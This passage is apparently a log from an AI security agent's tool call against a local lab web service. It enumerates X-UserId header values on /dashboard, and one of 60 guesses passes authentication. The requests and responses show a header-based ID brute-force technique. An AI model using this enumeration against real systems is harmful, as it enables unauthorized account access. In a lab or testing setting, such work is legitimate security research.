Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 44

Authentication Failed: invalid UserID (1234)
Keyword Match: not found

--- Request #46 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 44 bytes
Duration: 14ms
request #46 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 4242


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-438127096.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 44

Authentication Failed: invalid UserID (4242)
Keyword Match: not found

--- Request #47 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 44 bytes
Duration: 12ms
request #47 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 8888


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3181336153.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 44

Authentication Failed: invalid UserID (8888)
Keyword Match: not found

--- Request #48 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 44 bytes
Duration: 13ms
request #48 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 9999


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3253177217.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 44

Authentication Failed: invalid UserID (9999)
Keyword Match: not found

--- Request #49 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 42 bytes
Duration: 13ms
request #49 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 42


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-855710856.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 42

Authentication Failed: invalid UserID (42)
Keyword Match: not found

--- Request #50 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 41 bytes
Duration: 13ms
request #50 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 1


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3489791226.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 41

Authentication Failed: invalid UserID (1)
Keyword Match: not found

--- Request #51 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 41 bytes
Duration: 12ms
request #51 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 2


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2185845346.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 41

Authentication Failed: invalid UserID (2)
Keyword Match: not found

--- Request #52 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 41 bytes
Duration: 13ms
request #52 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 3


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2315383487.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 41

Authentication Failed: invalid UserID (3)
Keyword Match: not found

--- Request #53 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 43 bytes
Duration: 14ms
request #53 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 100


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-988004663.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 43

Authentication Failed: invalid UserID (100)
Keyword Match: not found

--- Request #54 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 44 bytes
Duration: 10ms
request #54 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 1000


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-876937991.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 44

Authentication Failed: invalid UserID (1000)
Keyword Match: not found

--- Request #55 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 45 bytes
Duration: 10ms
request #55 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 10000


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-195923537.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Authentication Failed: invalid UserID (10000)
Keyword Match: not found

--- Request #56 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 45 bytes
Duration: 13ms
request #56 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 99999


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-520203934.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 45

Authentication Failed: invalid UserID (99999)
Keyword Match: not found

--- Request #57 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 46 bytes
Duration: 13ms
request #57 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 100000


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3950640502.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 46

Authentication Failed: invalid UserID (100000)
Keyword Match: not found

--- Request #58 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 41 bytes
Duration: 14ms
request #58 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 5


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-747078275.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 41

Authentication Failed: invalid UserID (5)
Keyword Match: not found

--- Request #59 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 42 bytes
Duration: 13ms
request #59 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 10


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1539916156.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 42

Authentication Failed: invalid UserID (10)
Keyword Match: not found

--- Request #60 ---
URL: http://127.0.0.1:32770/dashboard
Path: /dashboard
HTTPS: false
Status: 400
Size: 42 bytes
Duration: 12ms
request #60 packet (preview):
GET /dashboard HTTP/1.1
Host: 127.0.0.1:32770
User-Agent: Mozilla/5.0
X-UserId: 20


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3827365850.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Mon, 30 Nov 2026 07:15:44 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 42

Authentication Failed: invalid UserID (20)
Keyword Match: not found

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /dashboard | 400 | 45 | 11ms | 
2 | /dashboard | 400 | 45 | 10ms | 
3 | /dashboard | 400 | 45 | 9ms | 
4 | /dashboard | 400 | 45 | 12ms | 
5 | /dashboard | 400 | 45 | 13ms | 
6 | /dashboard | 400 | 45 | 7ms | 
7 | /dashboard | 400 | 45 | 11ms | 
8 | /dashboard | 400 | 45 | 10ms | 
9 | /dashboard | 400 | 45 | 13ms | 
10 | /dashboard | 400 | 45 | 12ms | 
11 | /dashboard | 400 | 45 | 12ms | 
12 | /dashboard | 200 | 1896 | 16ms | 
13 | /dashboard | 400 | 45 | 13ms | 
14 | /dashboard | 400 | 45 | 14ms | 
15 | /dashboard | 400 | 45 | 12ms | 
16 | /dashboard | 400 | 45 | 15ms | 
17 | /dashboard | 400 | 45 | 10ms | 
18 | /dashboard | 400 | 45 | 12ms | 
19 | /dashboard | 400 | 45 | 13ms | 
20 | /dashboard | 400 | 45 | 13ms | 
21 | /dashboard | 400 | 45 | 16ms | 
22 | /dashboard | 400 | 45 | 12ms | 
23 | /dashboard | 400 | 45 | 13ms | 
24 | /dashboard | 400 | 45 | 12ms | 
25 | /dashboard | 400 | 45 | 12ms | 
26 | /dashboard | 400 | 45 | 13ms | 
27 | /dashboard | 400 | 45 | 11ms | 
28 | /dashboard | 400 | 45 | 13ms | 
29 | /dashboard | 400 | 45 | 15ms | 
30 | /dashboard | 400 | 45 | 8ms | 
31 | /dashboard | 400 | 45 | 11ms | 
32 | /dashboard | 400 | 45 | 12ms | 
33 | /dashboard | 400 | 45 | 15ms | 
34 | /dashboard | 400 | 45 | 11ms | 
35 | /dashboard | 400 | 45 | 10ms | 
36 | /dashboard | 400 | 45 | 11ms | 
37 | /dashboard | 400 | 45 | 12ms | 
38 | /dashboard | 400 | 45 | 13ms | 
39 | /dashboard | 400 | 45 | 12ms | 
40 | /dashboard | 400 | 45 | 12ms | 
41 | /dashboard | 400 | 44 | 14ms | 
42 | /dashboard | 400 | 45 | 8ms | 
43 | /dashboard | 400 | 44 | 13ms | 
44 | /dashboard | 400 | 44 | 12ms | 
45 | /dashboard | 400 | 44 | 12ms | 
46 | /dashboard | 400 | 44 | 14ms | 
47 | /dashboard | 400 | 44 | 12ms | 
48 | /dashboard | 400 | 44 | 13ms | 
49 | /dashboard | 400 | 42 | 13ms | 
50 | /dashboard | 400 | 41 | 13ms | 
51 | /dashboard | 400 | 41 | 12ms | 
52 | /dashboard | 400 | 41 | 13ms | 
53 | /dashboard | 400 | 43 | 14ms | 
54 | /dashboard | 400 | 44 | 10ms | 
55 | /dashboard | 400 | 45 | 10ms | 
56 | /dashboard | 400 | 45 | 13ms | 
57 | /dashboard | 400 | 46 | 13ms | 
58 | /dashboard | 400 | 41 | 14ms | 
59 | /dashboard | 400 | 42 | 13ms | 
60 | /dashboard | 400 | 42 | 12ms | 

[info] multi-packet summary: requests=60, sent=60, responses=60, filtered=0, errors=0, status=map[200:1 400:59]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/5_session_20261130_10e1a/task_react-http12700132770every_time_you_-3Mofn8Dc/tool_calls/40_do_http_request_enum_uid_wider/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/5_session_20261130_10e1a/task_react-http12700132770every_time_you_-3Mofn8Dc/tool_calls/40_do_http_request_enum_uid_wider/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/5_session_20261130_10e1a/task_react-http12700132770every_time_you_-3Mofn8Dc/tool_calls/40_do_http_request_enum_uid_wider/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/5_session_20261130_10e1a/task_react-http12700132770every_time_you_-3Mofn8Dc/tool_calls/40_do_http_request_enum_uid_wider/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/5_session_20261130_10e1a/task_react-http12700132770every_time_you_-3Mofn8Dc/tool_calls/40_do_http_request_enum_uid_wider/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/5_session_20261130_10e1a/task_react-http12700132770every_time_you_-3Mofn8Dc/tool_calls/40_do_http_request_enum_uid_wider/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/5_session_20261130_10e1a/task_react-http12700132770every_time_you_-3Mofn8Dc/tool_calls/40_do_http_request_enum_uid_wider/manifest.json)
